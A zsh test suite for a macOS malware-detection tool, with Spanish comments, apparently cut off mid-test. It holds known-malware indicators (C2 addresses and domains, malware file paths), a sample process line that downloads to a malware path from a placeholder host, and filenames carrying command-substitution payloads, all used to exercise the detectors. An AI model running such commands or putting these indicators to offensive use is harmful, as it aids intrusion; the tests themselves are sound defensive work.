# Revisiones del sistema. Cada prueba parte de la Mac limpia y simulada de lib.zsh.

# --- Generales ---

test_clean_home_has_no_findings() {
  setup
  all_checks
  nothing
}

test_home_with_spaces_and_quotes() {
  setup "l'été dev"
  all_checks
  nothing
  launch_item ~/Library/LaunchAgents/a.plist /opt/homebrew/bin/node
  check_persistence
  only alerta 3 suspicious_launch_item '~/Library/LaunchAgents/a.plist' "$DO_NOW"
  mkdir -p ~/.local/bin/AbCd1234/bin
  touch ~/.local/bin/AbCd1234/bin/node
  check_files
  only alerta 8 hidden_node '~/.local/bin/AbCd1234'
  mkdir ~/.n2
  task "mi código/l'app" 'npm run dev'
  check_campaign_family
  found alerta 11 campaign_file '~/.n2'
  found aviso 11 autorun_task "~/mi código/l'app/.vscode/tasks.json"
  (( $#FINDINGS == 2 ))
}

# Un comando que falla o no existe no puede parecer una Mac limpia.
test_failed_commands_are_blocked() {
  local row
  for row in 'lsof 1 check_network' 'ps 2 check_processes' 'ps 2 check_browser_flags' \
             'pkgutil 11 check_campaign_family' 'scutil 13 check_network_config' 'networksetup 13 check_network_config' \
             'security 13 check_network_config'; do
    setup
    script ${row%% *} 'exit 1'
    reset
    ${row##* }
    found aviso ${${=row}[2]} blocked 'macOS no lo permite'
    [[ $BLOCKED == ${${=row}[2]} ]]
  done
  setup
  script lsof 'exit 1'
  check_network
  only aviso 1 blocked $'\0''No se pudieron leer las conexiones de red: macOS no lo permite'$'\0' \
    $'\0''No se pudieron revisar las conexiones de red. Si ahí hay un problema, no se puede ver.'$'\0'
  setup
  script grep 'exit 2'  # 1 es que no encontró nada
  check_browser_flags
  only aviso 2 blocked $'\0''No se pudo leer la lista de procesos: macOS no lo permite'$'\0' \
    $'\0''No se pudo revisar la lista de procesos. Si ahí hay un problema, no se puede ver.'$'\0'
  setup
  PYTHON=/usr/bin/false check_campaign_family
  only aviso 11 blocked 'No se pudieron revisar las tareas de VS Code: la revisión falló' $'\0'"Si se repite, $OUR_FAULT"$'\0'
  PYTHON=/usr/bin/false check_native_hosts
  only aviso 5 blocked 'los puentes de los navegadores: la revisión falló'
  PYTHON=/usr/bin/false check_browsers
  [[ "$BLOCKED" == '6 7 12' && $FINDINGS != *macOS* ]]
  found aviso 6 blocked $'\0''No se pudieron revisar los navegadores: la revisión falló'$'\0'
  not_finished 'todos los navegadores' 6
  found aviso 6 blocked $'\0''No se pudieron revisar todos los navegadores: la revisión falló'$'\0'
  reset
  process 7 S x "Google Chrome --remote-debugging-port=9"
  PYTHON=/usr/bin/false check_browser_flags
  only aviso 2 blocked 'los navegadores abiertos: la revisión falló'
  PYTHON=/usr/bin/false check_supply_chain
  only aviso 10 blocked $'\0''la configuración de npm, pnpm y bun'$'\0' 'la configuración de npm, pnpm y bun: la revisión falló'
  has_yarn() { return 0; }
  PYTHON=/usr/bin/false check_supply_chain
  only aviso 10 blocked $'\0''la configuración de npm, pnpm, bun y yarn'$'\0' 'pnpm, bun y yarn: la revisión falló'
  PYTHON=/usr/bin/false check_network_config
  only aviso 13 blocked 'los puertos abiertos: la revisión falló'
}

# Lo que ya se encontró no se pierde. Python no atiende señales dentro de un patrón: tiene que cortarlo el sistema.
test_check_that_does_not_end_is_stopped_and_says_so() {
  setup
  extension 4
  task repo 'npm run dev'
  print min-release-age=0 > ~/.npmrc
  cp -R "$LIB" "$T/lib"
  LIB=$T/lib
  # slow ARCHIVO NOMBRE: en la copia, eso no termina nunca, y el límite es 1 s.
  slow() {
    sed -i '' -E -e 's/^(MAX|STOP)_SECONDS = 30/\1_SECONDS = 1/' \
      -e "s/^if __name__ == .*/import re; $2 = lambda *_: re.match('(a+)+b', 'a' * 64)\\n&/" "$LIB/$1"
    grep -qE '^(MAX|STOP)_SECONDS = 1 ' "$LIB/$1"
  }
  slow tasks.py Report.check_settings
  check_campaign_family
  found aviso 11 autorun_task
  found aviso 11 blocked 'No se pudieron revisar las tareas de VS Code: la revisión no terminó a tiempo'
  (( $#FINDINGS == 2 )) && [[ $BLOCKED == 11 ]]
  reset
  check_browsers
  [[ $(<"$DATA/browsers.json") == *'"name": "Chrome"'*'"complete": true'* ]]
  reset
  slow browsers.py Inventory.check_uncovered
  check_browsers --no-save
  [[ -f $DATA/browsers.json ]]  # revisar a mano no cambia nada
  reset
  check_browsers
  [[ ! -e $DATA/browsers.json ]]  # el «completo» de antes ya no vale
  found alerta 6 unpacked_extension
  found aviso 12 blocked 'los navegadores: la revisión no terminó a tiempo'
  [[ "$BLOCKED" == '6 7 12' ]]
  reset
  slow remote_ports.py network_addresses
  remote_access 'Sesión remota'
  check_network_config
  only aviso 13 blocked 'los puertos abiertos: la revisión no terminó a tiempo'
  kill $SERVER
  slow browsers.py Inventory.folders
  true | true  # lo que terminó bien antes no cuenta
  list_native_hosts
  only aviso 5 blocked 'los puentes de los navegadores: la revisión no terminó a tiempo'
  PYTHON=/usr/bin/false list_native_hosts
  found aviso 5 blocked 'los puentes de los navegadores: la revisión falló'
  reset
  slow protections.py is_enough
  check_supply_chain
  only aviso 10 blocked 'la revisión no terminó a tiempo'
}

# Si no es cosa de permisos, el consejo de darlos no sirve.
test_blocked_says_what_is_odd() {
  setup
  rm ~/.zshrc
  mkdir ~/.zshrc
  check_shell_files
  found aviso 4 blocked 'es una carpeta'
  [[ $FINDINGS != *(permiso|'no lo permite')* && $BLOCKED == 4 ]]
  only aviso 4 blocked '~/.zshrc'
  check_supply_chain
  [[ $FINDINGS != *permiso* ]]
  only aviso 10 blocked '~/.zshrc'
  rmdir ~/.zshrc
  print x > ~/.zshrc
  chmod 000 ~/.zshrc
  check_shell_files
  only aviso 4 blocked $'\0'"Comprueba que MacCodeGuard tenga permiso en Ajustes → Privacidad y seguridad → Acceso total al \
disco. Si ya lo tiene, mira los permisos de lo que no se pudo leer: otro programa pudo cambiarlos. Si están bien, $OUR_FAULT"$'\0'
}

test_unreadable_places_are_blocked() {
  setup
  chmod 000 ~/Library/LaunchAgents ~/Library/Caches ~/.npmrc "$T/root/etc/hosts"
  mkdir ~/Documents
  chmod 000 ~/Documents
  all_checks
  chmod 700 ~/Library/LaunchAgents ~/Library/Caches ~/Documents
  found aviso 3 blocked '~/Library/LaunchAgents'
  found aviso 8 blocked '~/Library/Caches'
  found aviso 9 blocked '/etc/hosts'
  found aviso 10 blocked '~/.npmrc'
  found aviso 11 blocked '~/Documents'
  [[ "$BLOCKED" == '3 8 9 10 11' ]]
}

# El nombre de un archivo lo elige cualquiera: no puede inventar campos ni hallazgos.
test_hostile_names_reach_the_log_whole() {
  setup
  local name=$'a\n\x1b[31m{x} $(touch x) `x` \'"*[b]\\'
  launch_item ~/Library/LaunchAgents/$name.plist node
  task $name 'npm run dev'
  check_persistence
  check_campaign_family
  (( $#FINDINGS == 2 ))
  [[ "$FINDINGS" != *$'\x1b'* ]]
  print -rn -- "${(j::)FINDINGS}" | "$PYTHON" -I -B "$LIB/events.py" "$DATA" reconcile --sections 3,11
  "$PYTHON" -I -B "$LIB/events.py" "$DATA" pending | grep -q autorun_task
  finding aviso 1 x $'a\0alerta' b c d
  [[ $FINDINGS[3] == $'aviso\0''1'$'\0x\0a?alerta\0b\0c\0d\0' ]]
}

test_finding_replaces_only_control_characters() {
  setup
  finding aviso 1 x $'\x01a\0\0\x7f\tb\n\x1b\xc3\xb1\r' '' $'\x0b' $'c\x1f'
  [[ $FINDINGS[1] == $'aviso\0''1'$'\0x\0?a???\tb\n?\xc3\xb1?\0\0?\0c?\0' ]]
}

# finding_time LETRAS CARÁCTER MEDIDAS…: deja en `reply` esas medidas y tres más, en microsegundos, y primero la menor.
finding_time() {
  local -F start
  local -i took
  local text=${(pl:$1::$2:)}
  reply=("${@[3,-1]}")
  repeat 3; do
    start=$EPOCHREALTIME
    finding aviso 1 x "$text" b c d
    took=$(( (EPOCHREALTIME - start) * 1000000 ))
    reply+=($took)
  done
  reply=(${(on)reply})
}

# Parte de estos textos la elige cualquier programa: con un costo que crece más que ellos, detendría la vigilancia.
test_finding_takes_time_in_proportion_to_the_text() {
  setup
  zmodload zsh/datetime
  local unit
  local -a small large
  for unit in $'\x7f' $'\0' $'\e[' a; do
    small=() large=()
    # Con la Mac ocupada una medida puede salir más lenta, nunca más rápida: antes de fallar se mide otra vez.
    repeat 10; do
      finding_time 16000 "$unit" $small
      small=($reply)
      finding_time 64000 "$unit" $large  # cuatro veces más; antes tardaba 17 veces más
      large=($reply)
      (( large[1] >= 9 * small[1] )) || continue 2
    done
    print -r -- "${(V)unit}: $small[1] µs y $large[1] µs"
    return 1
  done
}

test_read_findings_refuses_cut_input() {
  setup
  print -rn -- $'aviso\0''11'$'\0x\0s\0t\0\0a\0' | read_findings
  only aviso 11 x
  print -rn -- $'aviso\0''11'$'\0x' | not read_findings
}

# --- 1. Red ---

test_interpreter_on_shared_ip_is_alert() {
  setup
  local program
  for program in node python3.11 Python bun curl zsh; do
    connection $program 300 104.21.85.56:443
    check_network
    only alerta 1 c2_connection "$program está conectado a un servidor de un malware conocido" 'pid 300' 104.21.85.56 "$DO_NOW"
    : > "$T/connections"
  done
  connection node 300 '[2606:4700:3031::6815:5538]:443'
  check_network
  only alerta 1 c2_connection
}

test_similar_addresses_are_nothing() {
  setup
  connection node 300 104.21.85.5:443
  connection node 300 104.21.85.560:443
  connection node 300 4.21.85.56:443
  connection node 300 '[2606:4700:3031::6815:553]:443'
  print -rl -- 'n104.21.85.56:5000->192.168.1.9:443' 'n104.21.85.56:5000' >> "$T/connections"
  check_network
  nothing
}

test_app_on_shared_ip_is_warning() {
  setup
  connection 'Google\x20Chrome\x20He' 300 104.21.85.56:443
  connection 'Google\x20Chrome\x20He' 300 104.21.85.56:443
  check_network
  only aviso 1 c2_shared_ip 'Google Chrome He está conectado a una dirección que también usa un malware conocido' 104.21.85.56 \
    $'\0'"Si reconoces el programa y lo que tenías abierto en ese momento, márcalo como revisado. Si no, $FROM_WHERE"$'\0'
}

test_attacker_server_is_alert_for_any_app() {
  setup
  connection 'Google\x20Chrome\x20He' 300 $C2_IPS_FAMILY:1224
  check_network
  only alerta 1 c2_connection
}

# Ahí guardan sus programas TypeScript, pnpm o Cypress.
test_node_from_a_known_cache_with_a_connection_is_nothing() {
  setup
  connection node 300 140.82.112.3:443
  connection node 301 140.82.112.3:443
  process 300 S node "node $HOME/Library/Caches/typescript/5.9/node_modules/x/install.js"
  process 301 S node "node $HOME/Library/Caches/pnpm/dlx/0a1b2c3d/node_modules/.bin/../x/cli.js"
  check_network
  check_processes
  nothing
}

test_resolved_addresses_are_checked() {
  setup
  script curl "echo \"\$*\" >> '$T/curl'
    echo '{\"Answer\":[{\"type\":5,\"data\":\"x.example.\"},{\"type\":1,\"data\":\"8.8.4.4\"}]}'
    echo '{\"Answer\":[{\"type\":28,\"data\":\"2001:4860:4860:0:0:0:0:8844\"}]}'"
  connection node 300 8.8.4.4:443
  check_network
  nothing
  resolve_c2_ips
  check_network
  only alerta 1 c2_connection 8.8.4.4
  (( ${C2_IPS[(Ie)2001:4860:4860::8844]} && ${C2_IPS[(Ie)104.21.85.56]} ))
  [[ "$(<"$T/curl")" == '-q '*rg-telemetry.sbs*th-updates.sbs* ]]
  script curl 'exit 7'  # sin red, conserva lo que ya sabía
  resolve_c2_ips
  check_network
  only alerta 1 c2_connection 8.8.4.4
}

# Un dominio estacionado que responde 0.0.0.0 no puede convertir todo en alerta.
test_answers_that_are_not_public_are_ignored() {
  setup
  local before="$C2_IPS"
  stub curl '{"Answer":[{"data":"0.0.0.0"},{"data":"127.0.0.1"},{"data":"10.0.0.1"},{"data":"192.168.1.1"},{"data":"::"},
    {"data":"::1"},{"data":"fd00::1"},{"data":"fe80::1"},{"data":"224.0.0.251"},{"data":"::ffff:127.0.0.1"}]}'
  resolve_c2_ips
  [[ "$C2_IPS" == "$before" ]]
}

# --- 2. Procesos ---

# only_process NIVEL CÓDIGO EJECUTABLE ORDEN [TEXTO…]: lo que se informa si ese es el único proceso.
only_process() {
  : > "$T/processes"
  process 300 S "$3" "$4"
  check_processes
  only $1 2 $2 'pid 300' "${@[5,-1]}"
}

test_malware_process_is_alert() {
  local folder
  for folder in '' "l'été dev"; do
    setup "$folder"
    only_process alerta malware_process pay "$HOME/.n2/pay" 'Está corriendo un programa de un malware conocido' "$DO_NOW"
    only_process alerta malware_process python3.11 "$HOME/.n2/pay --puerto 1"  # el enlace es del malware
    only_process alerta malware_process python3.11 "python3 $HOME/.n2/pay" 'pid 300: python3 ~/.n2/pay'
    only_process alerta malware_process node-v20 "node $HOME/.n2/pay"
    only_process alerta malware_process python3.11 'python3 .n2/pay'
    only_process alerta malware_process python3.11 'python3 .npl x' $'\0.npl\0'  # el sujeto
    only_process alerta malware_process bash 'sh .vscode/pad0'
    only_process alerta malware_process pay .n2/pay
    only_process alerta malware_process otro .n2/pay
    only_process alerta malware_process node "node $HOME/Library/Caches/0a1b2c3d"
    only_process alerta malware_process node "$HOME/.local/bin/AbCd1234/bin/node $HOME/a.js"
    only_process alerta malware_process bash "/bin/sh $HOME/.n2/pay -c x"
    only_process alerta malware_process zsh "-zsh -f $HOME/.n2/pay"
    only_process alerta malware_process bash "bash -eo pipefail $HOME/.n2/pay -c x"
    # Estos parecen -c, pero corren el archivo.
    only_process alerta malware_process bash "bash -norc $HOME/.n2/pay"
    only_process alerta malware_process bash "bash -protected $HOME/.n2/pay"
    only_process alerta malware_process bash "bash -restricted $HOME/.n2/pay"
    only_process alerta malware_process bash "bash --restricted $HOME/.n2/pay"
    only_process alerta malware_process bash "bash a.sh -c $HOME/.n2/pay"
    only_process alerta malware_process bash "bash --rcfile -c $HOME/.n2/pay"
    only_process alerta malware_process zsh "zsh -ocbases $HOME/.n2/pay"
    only_process alerta malware_process bash "x-c $HOME/.n2/pay"
    only_process alerta malware_process curl "curl -o $HOME/.n2/pay x.example"
    only_process alerta malware_process python3.11 "sh -c $HOME/.n2/pay"  # se hace pasar por un shell
  done
}

# ps no separa los argumentos: si no queda claro dónde termina la ruta del ejecutable, es alerta.
test_malware_in_a_path_with_spaces_is_alert() {
  setup
  only_process alerta malware_process pay '/Volumes/Mi disco/.n2/pay -x'
  only_process alerta malware_process otro '/Volumes/Mi disco/.n2/pay'
  only_process alerta malware_process pay '/Volumes/Mi disco - viejo/.n2/pay'
  only_process alerta malware_process 0a1b2c3d4e5f6071 '/Volumes/rm ~x/Library/Caches/0a1b2c3d4e5f60718293'
  only_process alerta malware_process agente '/Volumes/Mi disco/.n2/pay/agente'
}

# Ni con una palabra de más, ni con bytes que no son texto, ni con el nombre de otro programa.
test_malware_process_cannot_hide() {
  setup
  only_process alerta malware_process node "node $HOME/.n2/pay mac-guard grep mac-code-guard"
  only_process alerta malware_process node $'node \xff\xfe /x/.local/bin/AbCd1234/bin/node'
  only_process alerta malware_process grep "$HOME/.n2/pay"
  only_process alerta malware_process .npl launchd  # así se llama el archivo: lo dice el sistema, no el proceso
  only_process alerta malware_process .npl "launchd -x $HOME/.n2/pay"
  print -r -- 'rm -f /x/.n2/pay' > "$T/processes"  # una línea de ps que no se entiende
  check_processes
  only alerta 2 malware_process
}

# signs PATRÓN: cada una de sus alternativas en una línea, sin lo que va entre paréntesis.
signs() { print -r -- "$1" | sed -E -e ':a' -e 's/\([^()]*\)//g' -e 'ta' | tr '|' '\n'; }

# Un número en hexadecimal es también el nombre de muchos archivos normales: una señal lleva siempre parte de una ruta. Y una
# vacía estaría en todos los textos.
test_no_sign_is_a_loose_text() {
  setup
  local sign name
  [[ "$(signs 'a/(b|(c|d))|/x( |$)|suelto|')" == $'a/\n/x\nsuelto' ]]
  for sign in "${(@f)$(signs "$MALWARE_PROCESS")}"; do
    [[ $sign == */* ]] || { print -r -- "Es un texto suelto: «$sign»"; return 1 }
  done
  for name in 0a1b2c3d4e5f 9c8b7a6f5e4d com.0a1b2c3d; do
    process 300 S node "node /x/proyecto/.next/server/chunks/$name.js"
    process 301 S $name "/x/$name/$name"
  done
  check_processes
  nothing
}

# Borrar o buscar el malware no puede poner el ícono en rojo.
test_command_that_mentions_malware_is_warning() {
  local folder
  for folder in '' "l'été dev"; do
    setup "$folder"
    only_process aviso malware_mentioned rm "rm $HOME/.n2/pay" 'rm (pid 300) menciona «.n2/pay»' \
      'Un programa menciona un archivo de un malware conocido' $'\0'"Es normal si tú o tu agente lo están buscando o borrando. Si no, $FROM_WHERE"$'\0'
    only_process aviso malware_mentioned rm "/bin/rm -rf $HOME/.n2/pay"
    only_process aviso malware_mentioned rm 'rm copia/.n2/pay'
    only_process aviso malware_mentioned grep 'grep .n2/pay'
    only_process aviso malware_mentioned grep '/usr/bin/grep .n2/pay'
    only_process aviso malware_mentioned rg "rg -F $HOME/.n2/pay"
    only_process aviso malware_mentioned vim 'vi .n2/pay'
    only_process aviso malware_mentioned vim "/usr/bin/vi $HOME/.n2/pay"
    only_process aviso malware_mentioned 2.1.355 "agente --prompt borra $HOME/.n2/pay"
    only_process aviso malware_mentioned 2.1.355 '/opt/bin/agente -p borra copia/.n2/pay'
    only_process aviso malware_mentioned Electron "/Applications/Un Editor.app/Contents/MacOS/Electron $HOME/.n2/pay"
    only_process aviso malware_mentioned zsh "zsh -c rm $HOME/.n2/pay && /bin/zsh -f x"
    only_process aviso malware_mentioned bash "/bin/sh -lc ls $HOME/.n2/pay"
    only_process aviso malware_mentioned bash "/bin/bash --norc -o pipefail -c cat $HOME/.n2/pay"
    only_process aviso malware_mentioned dash "/bin/sh -c rm $HOME/.n2/pay"
    # Así los usan los agentes y la integración continua.
    only_process aviso malware_mentioned bash "bash -euo pipefail -c rm $HOME/.n2/pay"
    only_process aviso malware_mentioned bash "/bin/bash --noprofile --norc -eo pipefail -c rm $HOME/.n2/pay"
    only_process aviso malware_mentioned bash "bash -ceuo pipefail rm $HOME/.n2/pay"
    only_process aviso malware_mentioned bash "bash -O extglob -c rm $HOME/.n2/pay"
    only_process aviso malware_mentioned bash "bash --rcfile $HOME/a -c rm $HOME/.n2/pay"
  done
}

# Un agente que limpia corre muchas órdenes distintas: revisado una vez, no avisa por cada una.
test_reviewed_mention_does_not_come_back_with_another_command() {
  setup
  process 300 S rm "rm $HOME/.n2/pay"
  save 2 check_processes
  pending malware_mentioned
  review_all
  not pending malware_mentioned
  : > "$T/processes"
  process 301 S rm 'rm -rf /x/.n2/pay --otra cosa'
  process 302 S rm 'rm .n2/pay'
  save 2 check_processes
  (( $#FINDINGS == 2 ))
  not pending malware_mentioned
  process 303 S vim "vim $HOME/.n2/pay"  # otro programa sí
  save 2 check_processes
  pending malware_mentioned
  review_all
  : > "$T/processes"
  process 303 S vim "vim $HOME/.n2/pay"  # y que ya no esté el primero no es una novedad
  save 2 check_processes
  not pending malware_mentioned
}

test_our_own_processes_are_nothing() {
  setup
  process $$ S zsh 'zsh /x/.n2/pay'
  PARENT=$$ process 301 S python3.9 'python3 /x/.n2/pay'
  check_processes
  nothing
}

test_frozen_notification_center_is_alert() {
  setup
  process 300 T vim 'vim NotificationCenter.swift'
  check_processes
  nothing
  (( ! $#FROZEN_PIDS ))
  process 301 T usernotification /System/Library/PrivateFrameworks/X.framework/Support/usernotificationsd
  process 302 T NotificationCent /System/Library/CoreServices/NotificationCenter.app/Contents/MacOS/NotificationCenter
  check_processes
  only alerta 2 notifications_frozen 'usernotificationsd (pid 301)' 'NotificationCenter (pid 302)' \
    'Hay malware que lo detiene para que no veas los avisos de macOS.' \
    $'\0'"${${DO_NOW#?}%?} Después, «mac-code-guard --fix» lo vuelve a poner en marcha."$'\0'
  [[ "$FROZEN_PIDS" == '301 302' ]]
}

# --- 2. Navegadores que otro programa puede controlar ---

CHROME='/Applications/Google Chrome.app/Contents/MacOS/Google Chrome'

test_browser_with_remote_debugging_is_alert() {
  setup
  process 300 S 'Google Chrome' "$CHROME --remote-debugging-port=9222"
  process 301 S 'Google Chrome He' "$CHROME Helper --type=gpu-process --remote-debugging-port=9222"
  check_browser_flags
  only alerta 2 real_profile_debug 'Chrome (pid 300)'
}

# Corre cada 10 s: Python solo arranca si hay algo que mirar.
test_python_starts_only_for_a_browser_with_those_options() {
  setup
  local option
  process 300 S 'Google Chrome' "$CHROME --profile-directory=Default --remote-debugging-portal"
  PYTHON=/usr/bin/false check_browser_flags
  nothing
  for option in --remote-debugging-port=0 --remote-debugging-pipe --load-extension=/x --disable-extensions-except=/x; do
    : > "$T/processes"
    process 300 S 'Google Chrome' "$CHROME $option"
    PYTHON=/usr/bin/false check_browser_flags
    only aviso 2 blocked
  done
}

# Cada corrida de pruebas usa otra carpeta temporal: revisado una vez, no vuelve a avisar.
test_reviewed_empty_profile_does_not_come_back_with_another_folder() {
  setup
  local folder
  for folder in "$T/uno" "$T/dos"; do
    mkdir "$folder"
    : > "$T/processes"
    process $RANDOM S 'Google Chrome' "$CHROME --user-data-dir=$folder --remote-debugging-pipe"
    save 2 check_browser_flags
    [[ $folder == */dos ]] || { pending empty_profile_debug; review_all }
    (( $#FINDINGS == 1 ))
    not pending empty_profile_debug
  done
}

# --- 3. Arranque automático ---

test_launch_item_that_runs_node_is_alert() {
  setup
  local file="$T/root/Library/LaunchAgents/com.example.app.plist"
  launch_item "$file" /opt/homebrew/bin/node /x/a.js
  check_persistence
  only alerta 3 suspicious_launch_item /Library/LaunchAgents/com.example.app.plist node
  launch_item "$file" /usr/bin/env node /x/a.js
  check_persistence
  only alerta 3 suspicious_launch_item
  launch_item "$file" /bin/sh -c 'cd /x; "/x/node" a.js'
  check_persistence
  only alerta 3 suspicious_launch_item
  launch_item "$file" /x/a.js
  plutil -replace Program -string /x/node "$file"
  plutil -convert binary1 "$file"
  check_persistence
  only alerta 3 suspicious_launch_item
  launch_item "$file" /x/nodemon /x/node-exporter /x/node.app/run
  check_persistence
  nothing
}

test_launch_item_with_malware_signs_is_alert() {
  setup
  launch_item ~/Library/LaunchAgents/com.0a1b2c3d.plist /bin/ls
  check_persistence
  only alerta 3 suspicious_launch_item 'su nombre es como los que usa un malware conocido.'
  rm ~/Library/LaunchAgents/*
  launch_item "$T/root/Library/LaunchDaemons/a.plist" /x/Library/Caches/a
  check_persistence
  only alerta 3 suspicious_launch_item /Library/LaunchDaemons/a.plist
  rm "$T/root/Library/LaunchDaemons/"*
  launch_item "$T/a.plist" /x/.local/bin/a
  ln -s "$T/a.plist" ~/Library/LaunchAgents/a.plist
  check_persistence
  only alerta 3 suspicious_launch_item '~/Library/LaunchAgents/a.plist'
}

test_own_agents_are_recognized_only_by_their_full_path() {
  setup
  baseline
  local name
  for name in launcher bar update; do
    launch_item "$T/root/Library/LaunchAgents/dev.maccodeguard.$name.plist" /bin/ls
  done
  check_persistence
  nothing
  launch_item "$T/root/Library/LaunchAgents/dev.maccodeguard.other.plist" /bin/ls
  check_persistence
  only aviso 3 new_launch_item dev.maccodeguard.other.plist
  rm "$T/root/Library/LaunchAgents/"*
  launch_item ~/Library/LaunchAgents/dev.maccodeguard.bar.plist /bin/ls
  check_persistence
  only aviso 3 new_launch_item '~/Library/LaunchAgents/dev.maccodeguard.bar.plist'
}

test_launch_item_missing_from_the_baseline_is_warning() {
  setup
  launch_item ~/Library/LaunchAgents/a.plist /bin/ls
  check_persistence
  nothing
  baseline 'LA ~/Library/LaunchAgents/a.plist.old' 'LA /Library/LaunchAgents/a.plist'
  check_persistence
  only aviso 3 new_launch_item '~/Library/LaunchAgents/a.plist' \
    $'\0'"Si acabas de instalar algo y lo reconoces, márcalo como revisado. Si no, $SOURCE"$'\0'
  baseline 'LA ~/Library/LaunchAgents/a.plist'
  check_persistence
  nothing
}

# Si es de otro usuario, quizá nunca se pueda leer: es un aviso que se puede aceptar.
test_launch_item_that_is_damaged_or_foreign_is_warning() {
  setup
  local file=~/Library/LaunchAgents/a.plist
  print -r -- 'no es un plist' > "$file"
  check_persistence
  (( ! $#BLOCKED ))
  only aviso 3 unreadable_launch_item '~/Library/LaunchAgents/a.plist' \
    $'\0'"Si reconoces de qué programa es, márcalo como revisado. Si no, $SOURCE"$'\0'
  launch_item "$file" /bin/ls
  script plutil 'exit 1'
  check_persistence
  only aviso 3 unreadable_launch_item
  launch_item "$file" node  # aun así, lo que se alcanza a ver cuenta
  check_persistence
  only alerta 3 suspicious_launch_item
  ln -sf /dev/zero "$file"  # es de root
  check_persistence
  (( ! $#BLOCKED ))
  only aviso 3 unreadable_launch_item
}

test_own_launch_item_that_cannot_be_read_is_blocked() {
  setup
  local file=~/Library/LaunchAgents/a.plist
  mkfifo "$file"  # dejaría esperando para siempre a quien lo abra
  check_persistence
  [[ "$BLOCKED" == 3 ]]
  only aviso 3 blocked '~/Library/LaunchAgents/a.plist'
  rm "$file"
  launch_item "$file" node
  stays_open 3 check_persistence suspicious_launch_item 000 "$file"
  stays_open 3 check_persistence suspicious_launch_item 600 ~/Library/LaunchAgents
  mkdir ~/cerrada
  mv "$file" ~/cerrada
  ln -s ~/cerrada/a.plist "$file"
  stays_open 3 check_persistence suspicious_launch_item 000 ~/cerrada
}

test_padding_does_not_hide_a_launch_item() {
  setup
  local file=~/Library/LaunchAgents/a.plist
  launch_item "$file" /x/.local/bin/AbCd1234/bin/node
  printf '%1100000s' '' >> "$file"
  check_persistence
  only alerta 3 suspicious_launch_item 'menciona «.local/bin/», que es una señal de un malware conocido.'
  launch_item "$file" /bin/ls
  printf '%1100000s' '' >> "$file"
  check_persistence
  only aviso 3 blocked '~/Library/LaunchAgents/a.plist'
}

# --- 5. Puentes entre el navegador y otros programas ---

test_malware_native_host_is_alert() {
  setup
  local folder program shown
  local -a programs=(
    "$HOME/.local/bin/AbCd1234/host" "$HOME/Library/Caches/0a1b2c3d" '\/Users\/x\/.local\/bin\/y' '/x\/Library\/Caches/y'
    '/x/\u002elocal/bin/y' '/x/.loc\u0061l/bin/y' '/x/.local\u002Fbin/y'
  )
  for program in $programs; do
    native_host "$SUPPORT/Google/Chrome" com.example.app "$program"
    check_native_hosts
    only alerta 5 malware_native_host '~/Library/Application Support/Google/Chrome/NativeMessagingHosts/com.example.app.json' \
      "$DO_NOW"
  done
  rm -r "$SUPPORT/Google"
  for folder in "$SUPPORT/"{'Arc/User Data','Microsoft Edge',com.operasoftware.Opera} \
                "$T/root/Library/"{Google/Chrome,Microsoft/Edge,'Application Support/Chromium'}; do
    native_host "$folder" com.0a1b2c3d /Applications/X.app/x
    check_native_hosts
    show "$folder/NativeMessagingHosts/com.0a1b2c3d.json"
    shown=$REPLY
    only alerta 5 malware_native_host "$shown"
    baseline "NMH $shown"  # que ya estuviera no lo hace bueno
    check_native_hosts
    only alerta 5 malware_native_host "$shown"
    rm -r "$folder" "$DATA/baseline.txt"
  done
  native_host "$SUPPORT/Chromium" x "$HOME/.local/bin/x"
  folder="$SUPPORT/Chromium/NativeMessagingHosts"
  mv "$folder/x.json" "$folder/.x.JSON"
  check_native_hosts
  only alerta 5 malware_native_host
  { print -n '\0'; print -r -- "$HOME/.local/bin/x" } > "$folder/.x.JSON"
  check_native_hosts
  only alerta 5 malware_native_host
}

test_native_host_missing_from_the_baseline_is_warning() {
  setup
  native_host "$SUPPORT/Google/Chrome" com.example.app '/Applications/L\u00e9a \u0026 x.app/host'
  native_host "$T/root/Library/Google/Chrome" com.example.app /Applications/X.app/host
  touch "$SUPPORT/Google/Chrome/NativeMessagingHosts/"{.DS_Store,leeme.txt}
  check_native_hosts
  nothing
  baseline 'MARK browsers' 'NMH /Library/Google/Chrome/NativeMessagingHosts/com.example.app.json'
  check_native_hosts
  only aviso 5 new_native_host '~/Library/Application Support/Google/Chrome/NativeMessagingHosts/com.example.app.json' \
    $'\0'"Si acabas de instalar algo y lo reconoces, márcalo como revisado. Si no, $SOURCE"$'\0'
}

test_native_host_that_cannot_be_read_is_blocked() {
  setup
  local folder="$SUPPORT/Google/Chrome/NativeMessagingHosts"
  native_host "${folder:h}" com.example.app "$HOME/.local/bin/x"
  stays_open 5 check_native_hosts malware_native_host 000 "$folder/com.example.app.json"
  stays_open 5 check_native_hosts malware_native_host 000 "$folder"
  stays_open 5 check_native_hosts malware_native_host 600 "$folder"
  rm "$folder/com.example.app.json"
  save 5 check_native_hosts
  not pending malware_native_host
  { print -r -- "/.local/bin/x"; head -c 1100000 /dev/zero } > "$folder/com.example.app.json"  # el relleno no lo esconde
  check_native_hosts
  only alerta 5 malware_native_host
  native_host "${folder:h}" com.example.app /Applications/X.app/host
  baseline 'MARK browsers' 'LA ~/x'
  stays_open 5 check_native_hosts new_native_host 000 "$DATA/baseline.txt"
}

test_damaged_native_host_is_warning_and_closes_nothing() {
  setup
  local file="$SUPPORT/Google/Chrome/NativeMessagingHosts/com.example.app.json"
  native_host "$SUPPORT/Google/Chrome" com.example.app "$HOME/.local/bin/x"
  save 5 check_native_hosts
  pending malware_native_host
  head -c 1100000 /dev/zero > "$file"
  save 5 check_native_hosts
  [[ -z "$BLOCKED" ]]
  pending malware_native_host
  only aviso 5 damaged_browser_file 'com.example.app.json es demasiado grande' \
    $'\0'"Si reconoces el programa que lo puso y ya no lo usas, puedes borrar ese archivo. Si no lo reconoces, $SOURCE"$'\0'
  rm "$file"
  mkfifo "$file"  # aceptar lo anterior no acepta esto
  check_native_hosts
  only aviso 5 damaged_browser_file 'com.example.app.json no es un archivo normal'
}

# Lo que no se pudo revisar no queda aprobado: cuando se entienda, es nuevo.
test_damaged_native_host_is_not_in_the_baseline() {
  setup
  watch_browsers
  local folder="$SUPPORT/Google/Chrome"
  native_host "$folder" com.example.app /Applications/X.app/host
  head -c 1100000 /dev/zero > "$folder/NativeMessagingHosts/com.example.otro.json"
  system_baseline > "$T/before"
  baseline ${(f)"$(<"$T/before")"}
  native_host "$folder" com.example.otro /Applications/X.app/host
  check_native_hosts
  only aviso 5 new_native_host com.example.otro.json
